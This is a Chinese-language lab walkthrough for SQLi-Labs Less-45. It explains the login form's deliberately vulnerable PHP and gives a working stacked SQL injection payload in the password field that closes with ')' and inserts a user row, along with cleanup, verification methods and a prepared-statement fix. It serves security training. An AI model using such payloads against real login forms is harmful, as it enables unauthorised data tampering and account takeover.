# SQLi-Labs Less-45 登录框堆叠注入（盲） 通关笔记

> L45 = L43 去掉报错输出。
>
> 闭合还是 `')`，注入点还是密码字段。

---

## 一、这题在干什么

| 项目 | 内容 |
| --- | --- |
| 靶场 | SQLi-Labs |
| 关卡 | Less-45 (POST - Stacked Query - Blind) |
| 地址 | `http://localhost/sqli-labs/Less-45/` |
| 注入点 | `login_password` |
| 闭合 | `')` |
| 报错输出 | ❌ 没有 |

---

## 二、后台代码

```php
$username = mysqli_real_escape_string($con1, $_POST["login_user"]);
$password = $_POST["login_password"];

$sql = "SELECT * FROM users WHERE username=('$username') and password=('$password')";

if (@mysqli_multi_query($con1, $sql)) {
    // 无输出
}
```

**注意：没有 `mysqli_error`。**

---

## 三、我的解题步骤

### 步骤 1：判断闭合

**没有报错 → 只能靠"登录成功/失败"的差异，或者按规律猜。**

**L45 的 SQL 和 L43 一样 → 闭合是 `')`。**

### 步骤 2：堆叠插入

```
login_user=admin
login_password=1'); insert into users(id,username,password) values(92,0x733435,0x733435) -- 
```

> `0x733435` = `s45`

**数据库确认：**

```
id=92, username=s45
```

**实测成功。**

### 步骤 3：清理

```sql
delete from security.users where id=92;
```

---

## 四、原理分析

### 4.1 无回显时怎么验证

| 方法 | 说明 |
| --- | --- |
| 查数据库 | 最直接 |
| 旁路查询 | 用 Less-1 查 id=92 |
| 改密码后登录 | 改 admin 密码 → 用新密码登录 |

**第三种最有说服力。**

### 4.2 和 L43 的差别

| | L43 | **L45** |
| --- | --- | --- |
| 闭合 | `')` | `')` |
| 报错 | ✅ | ❌ |
| 堆叠 | ✅ | ✅ |

---

## 五、踩坑

### 坑 1：等报错

**这关不显示报错。**

### 坑 2：只写 `'`

**括号没闭合。**

### 坑 3：不验证

**堆叠注入没有回显，必须主动确认。**

---

## 六、防御

```php
$stmt = $mysqli->prepare("SELECT * FROM users WHERE username=? AND password=?");
$stmt->bind_param('ss', $username, $password);
$stmt->execute();
```

---

## 七、总结

| 要点 | 内容 |
| --- | --- |
| 闭合 | `')` |
| 报错 | 无 |
| 堆叠 | `'); insert ... -- ` |
| 验证 | 查库 |

**一句话**：

> **L45 = L43 变"哑巴"——能改数据，但不告诉你结果。**

---

## 参考

- [sqli-labs GitHub](https://github.com/Audi-1/sqli-labs)
